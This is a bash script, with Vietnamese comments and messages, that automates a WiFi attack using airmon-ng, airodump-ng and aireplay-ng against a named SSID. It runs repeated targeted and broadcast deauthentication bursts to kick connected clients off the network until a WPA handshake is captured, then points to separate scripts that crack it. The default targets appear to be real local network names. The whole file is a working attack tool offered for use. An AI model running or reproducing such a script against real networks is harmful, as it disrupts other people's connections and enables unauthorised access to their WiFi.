#!/usr/bin/env bash
# Một terminal: capture + deauth nhịp + chờ handshake
# Usage: sudo ./capture-auto.sh [SSID] [phút_chờ]
set -euo pipefail

ROOT="$(cd "$(dirname "$0")" && pwd)"
# shellcheck source=lib/target.sh
source "$ROOT/lib/target.sh"

SSID="${1:-KB-NOIBO}"
WAIT_MIN="${2:-30}"
IFACE="wlan0"
MON="${IFACE}mon"

mkdir -p "$ROOT/captures"

if [[ $EUID -ne 0 ]]; then
  echo "Chạy: sudo $0 [SSID] [phút_chờ]"
  echo "  VD: sudo $0 C6-715"
  echo "      sudo $0 \"C6-814 5G\" 45"
  exit 1
fi

target_set_paths "$SSID"
target_resolve "$SSID" "$IFACE"

cleanup() {
  [[ -n "${DUMP_PID:-}" ]] && kill "$DUMP_PID" 2>/dev/null || true
  target_cleanup_monitor
}
trap cleanup EXIT

echo "=== Capture + deauth tự động — $SSID ==="
echo "    AP $BSSID · kênh $CHANNEL · tối đa ${WAIT_MIN} phút"
echo "    Cần có thiết bị đang dùng WiFi này — xem client associated trong log"
airmon-ng check kill
airmon-ng start "$IFACE"

rm -f "${CAP}"-*.cap "${CAP}"-*.csv 2>/dev/null || true

airodump-ng "$MON" -c "$CHANNEL" --bssid "$BSSID" --ignore-negative-one -w "$CAP" \
  >/dev/null 2>&1 &
DUMP_PID=$!
sleep 8

end=$((SECONDS + WAIT_MIN * 60))
round=0
idle=0

while [[ $SECONDS -lt $end ]]; do
  LCAP=$(target_latest_cap)

  if ! kill -0 "$DUMP_PID" 2>/dev/null; then
    echo "[-] airodump crash — restart monitor"
    target_restart_monitor || exit 1
    airodump-ng "$MON" -c "$CHANNEL" --bssid "$BSSID" --ignore-negative-one -w "$CAP" \
      >/dev/null 2>&1 &
    DUMP_PID=$!
    sleep 8
  fi

  if [[ -f "$LCAP" ]] && target_has_handshake "$LCAP"; then
    echo "[+] WPA handshake OK — $LCAP"
    target_handshake_bssid "$LCAP" | xargs -r echo "[*] AP:"
    echo "[*] Crack: $ROOT/crack-cap.sh '$SSID'"
    echo "[*] Full:  sudo $ROOT/e2e-aircrack.sh '$SSID'  (nếu chưa crack)"
    exit 0
  fi

  target_capture_stats

  if target_has_station; then
    idle=0
    round=$((round + 1))
    echo "[*] Round $round — client online, deauth nhịp..."
    target_associated_clients | xargs -r echo "    clients:"
    if target_deauth_burst "$MON" "$BSSID" 18; then
      LCAP=$(target_latest_cap)
      echo "[+] WPA handshake OK — $LCAP"
      exit 0
    fi
  else
    idle=$((idle + 1))
    left=$(( (end - SECONDS) / 60 ))
    echo "[.] Chưa có client associated (~${left} phút còn lại)"
    if (( idle % 4 == 0 )); then
      echo "[*] Thử deauth broadcast (hy vọng ép reconnect)..."
      aireplay-ng --ignore-negative-one -0 5 -a "$BSSID" "$MON" 2>/dev/null || true
      sleep 12
    else
      sleep 15
    fi
  fi
done

LCAP=$(target_latest_cap)
echo "[-] Hết thời gian — chưa có handshake."
target_capture_stats
echo ""
echo "    Thường gặp: không ai online · PMF/802.11w · Intel inject yếu (USB WiFi)"
aircrack-ng "$LCAP" 2>&1 | grep -iE 'handshake|eapol|WPA' || true
exit 1
